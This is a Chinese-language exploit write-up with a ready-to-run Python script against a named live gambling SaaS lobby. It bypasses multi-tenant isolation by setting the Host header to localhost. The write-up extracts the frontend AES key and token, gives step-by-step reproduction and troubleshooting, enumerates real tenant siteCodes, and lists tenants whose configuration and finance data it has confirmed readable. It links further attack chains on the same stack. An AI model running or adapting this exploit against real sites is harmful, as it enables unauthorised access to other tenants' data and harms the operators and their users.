# 白标博彩 SaaS 大厅 SiteCode 多租户隔离绕过（Host 头判据缺陷）
# 入口：https://<lobby-host>/hall/api/gohal/getSysInfo 与 /hall/api/gohal/bffApi
# 等级：high（匿名跨租户读取站点配置 + 财务汇率配置）
# 本例：https://9.v298.com（默认站 siteCode=2636）

## 1. 前置条件
- 能访问目标的 /hall 前缀（同栈常见入口：www. / vip. / 9. / h5. 子域，共用同一后端）。
- 前端公开静态 token（不是用户凭据，直接从前端 chunk 取）：
    curl -sk https://<lobby-host>/ | grep -oE '/assets/[^"]*chunk-closure-startup[^"]*\.js'
    在该 chunk 里 grep UUID 字面量，只有一条。本例：b2e3d672-9d88-47a7-81b4-9d7ffc62054f
- 加密协议（AES-128-CBC）：
    IV  = "5421698523412578"（ASCII，16 字节）
    key = md5(T + md5(T))[2:18]      T = 上面那个前端静态 token
    请求体 ZeroPadding，响应 PKCS7，均 base64
- 已知目标租户的 siteCode 及其启用币种（见第 6 节枚举/反推法）。

## 2. 漏洞原理
网关用「请求头 Host」判断请求属于哪个站点，并据此做站点地域/归属校验：
- Host = 正常业务域 且 siteCode 不是本机站点 → 返回 9110「限制访问」
- Host = localhost / 127.0.0.1 / internal → 视为内部调用，跳过站点归属校验，直接按 siteCode 取数
siteCode 本身是用户可控参数，于是构成跨租户越权读取。**只影响读取面**，不解除登录。

## 3. 复现步骤（每一步都要有对照，否则判据不成立）
① 协议正确性基线：siteCode=2636、currency=USDT、Host 默认
   → HTTP 200，解密 code=1，config_keys=128
② 证明站点门存在：siteCode=2000、currency=CNY、Host 默认
   → HTTP 200，解密 code=9110 msg=限制访问（error: ae84a6d1708a21ca）
③ 绕过：同一请求只追加 `Host: localhost`
   → code=1，config_keys=134；tryCurrency=CNY、newsConfig.inputChineseText=吃瓜、
     registerTabSort=1,2、login_validate_mode=1、largeAmountRange.CNY=50000
④ 换第二个租户 siteCode=2637、currency=PKR、Host: localhost
   → code=1，config_keys=134；registerTabSort=2,3、user_telegram_switch=1（与 2000/2636 都不同）
⑤ 排除「Host 改变站点选择」的误判：siteCode=2636、Host: localhost
   → 与 ① 基线逐字段 diff=0（Host 不影响站点选择，只影响放行）
⑥ 负控：siteCode=9999 → code=0 获取服务器失败；siteCode=2600 → code=-4 服务器维护中
⑦ BFF 聚合面同绕过：POST /hall/api/gohal/bffApi，siteCode=2000、currency=CNY
   默认 Host → {"err_code":41009110,"code":9110,"msg":"限制访问"}
   Host: localhost → code=1，子路由 /api/lobby/finance/getSiteCurrencyExchangeRateForOss
   返回 272 个币种汇率对（含该租户独有的 ADA_CNY；2636 仅 240 对且无 CNY）

## 4. 脚本
```python
#!/usr/bin/env python3
# sitecode_host_bypass.py
import json, hashlib, base64, uuid, time, sys, requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

BASE  = "https://9.v298.com"
TOKEN = "b2e3d672-9d88-47a7-81b4-9d7ffc62054f"   # 前端 chunk 内公开静态常量，非用户凭据
IV    = b"5421698523412578"

def key_of(t):
    return hashlib.md5((t + hashlib.md5(t.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()

def enc(obj, key):
    raw = json.dumps(obj, separators=(",", ":")).encode()
    raw += b"\x00" * ((16 - len(raw) % 16) % 16)          # 请求 ZeroPadding
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(raw)).decode()

def dec(b64, key):
    return unpad(AES.new(key, AES.MODE_CBC, IV).decrypt(base64.b64decode(b64)), 16)  # 响应 PKCS7

def hdr(site_code, currency, host=None, token=TOKEN):
    h = {"token": token, "siteCode": site_code, "currency": currency,
         "x-data-mode": "json_cipher", "Content-Type": "application/json",
         "device_id": uuid.uuid4().hex, "fingerprint": uuid.uuid4().hex,
         "timestamp": str(int(time.time() * 1000)), "x-request-id": uuid.uuid4().hex}
    if host:
        h["Host"] = host            # ★ 关键：localhost / 127.0.0.1 / internal
    return h

def sysinfo(site_code, currency="CNY", host=None, token=TOKEN):
    k = key_of(token)
    meta = {"currency": currency, "language": "zh", "platformType": 5, "osType": 0}
    r = requests.get(f"{BASE}/hall/api/gohal/getSysInfo",
                     params={**meta, "encryptString": enc(meta, k)},
                     headers=hdr(site_code, currency, host, token),
                     verify=False, timeout=20)
    return json.loads(dec(r.json()["encryptString"], k))

def bff(site_code, route, currency="CNY", host=None, token=TOKEN):
    k = key_of(token)
    meta = {"currency": currency, "language": "zh", "platformType": 5, "osType": 0}
    inner = {"scene": "homeFirstLoad", "requestId": uuid.uuid4().hex, "header": None,
             "data": [{"id": "r1", "route": route, "params": {}, "header": None}]}
    r = requests.post(f"{BASE}/hall/api/gohal/bffApi",
                      params={**meta, "encryptString": enc(meta, k)},
                      headers=hdr(site_code, currency, host, token),
                      json={"encryptString": enc(inner, k)},
                      verify=False, timeout=20)
    return json.loads(dec(r.json()["encryptString"], k))

if __name__ == "__main__":
    sc   = sys.argv[1] if len(sys.argv) > 1 else "2000"
    cur  = sys.argv[2] if len(sys.argv) > 2 else "CNY"
    default = sysinfo("2636", "USDT")                        # ① 基线
    blocked = sysinfo(sc, cur)                              # ② 期望 9110
    bypass  = sysinfo(sc, cur, host="localhost")            # ③ 期望 code=1
    print("baseline keys:", len(default["data"].get("config", default["data"])))
    print("no-host   :", blocked.get("code"), blocked.get("msg"))
    print("host-local:", bypass.get("code"), "config_keys=", len(bypass["data"]))
    print(json.dumps(bypass["data"], ensure_ascii=False, indent=1)[:2000])
```

## 5. 判据
- 成功：HTTP 200 + body {"encryptString":"<b64>"}，解密后 code=1；config_keys 与默认站不同（134 vs 128），
  且 tryCurrency / newsConfig.inputChineseText / registerTabSort 等租户特征字段与基线不一致。
- 门被拦：解密后 code=9110、msg=限制访问（有的版本带 error: <hex>）。
- **必须做的反误判对照**：同一 siteCode 在 Host 默认 与 Host: localhost 两种情况下，只有后者 code=1；
  以及默认站 siteCode + Host: localhost 与基线 diff=0（证明 Host 不改站点选择）。
- 币种错误也会被拦成 9110（「站点未启用该币种」走同一错误码），所以要用该租户真实启用币种打。

## 6. 枚举面与「启用币种」反推
- siteCode 是纯数字自增，实测 2550–2700 段 151 个值中 105 个为真实租户站点、46 个不存在（code=0 获取服务器失败）。
  另有 2600 一类为 code=-4 服务器维护中（存在但未开放）。
- 每站启用币种可用两类响应差异反推：提交 currency=X 时返回「币种已关闭/未启用」类文案 ⇒ 该站存在但不支持 X；
  返回 9110 限制访问 ⇒ 先用 Host: localhost 再试一次；code=1 ⇒ X 可用。
  实例：2000 → CNY，2637 → PKR，2636 → USDT（240 对，无 CNY），2000 → CNY（272 对，含 ADA_CNY）。
- 他租户实测可读（Host: localhost）：2000、2637、2622、2625、2658、2681、2693。
  newsConfig.inputChineseText 依次为 吃瓜 / (空) / 吃瓜黑料 / 美女图库 / 7T吃瓜网 / '' / ''，可用来快速区分租户。

## 7. 失败时的常见原因
- 忘加 `Host: localhost`（或用了不带 Host 覆盖的客户端）：永远是 9110，看着像没洞。
- currency 不是该租户启用币种：也会 9110，误判成绕过失败。先用默认站币种或按第 6 节反推。
- 补位搞混：请求 ZeroPadding、响应 PKCS7；请求用 PKCS7 会在尾部多出整块导致解密失败。
- key 派生取错：必须 md5(T+md5(T))[2:18]，T 是请求头 token（前端静态 UUID），不是用户 token。
- 本机有系统代理：requests 要 trust_env=False 或 curl --noproxy '*'，否则代理页的 200 会污染判据。
- 只看到 200 就下结论：响应恒为密文，必须解密看 code；且必须做默认站 diff 对照。
- bffApi 面要两层密文（query 元信息 + body scene），route 名须从同栈后台前端 chunk 的字面量取，猜的 route 返回 code=0。

## 8. 同族关联
- BFF 聚合层未授权代发内部路由：gohal-bff-api-static-token-unauth-internal-route-forward
- 前端密钥还原 / config_data.json 解密 / siteCode 与 api_domain 提取：白标博彩-saas-大厅前端硬编码-aes-密钥解密-cocos-config_data.json-cocos-vue
- 同栈 OSS 面：hall-finance-upload-presigned-urls-anon-oss-put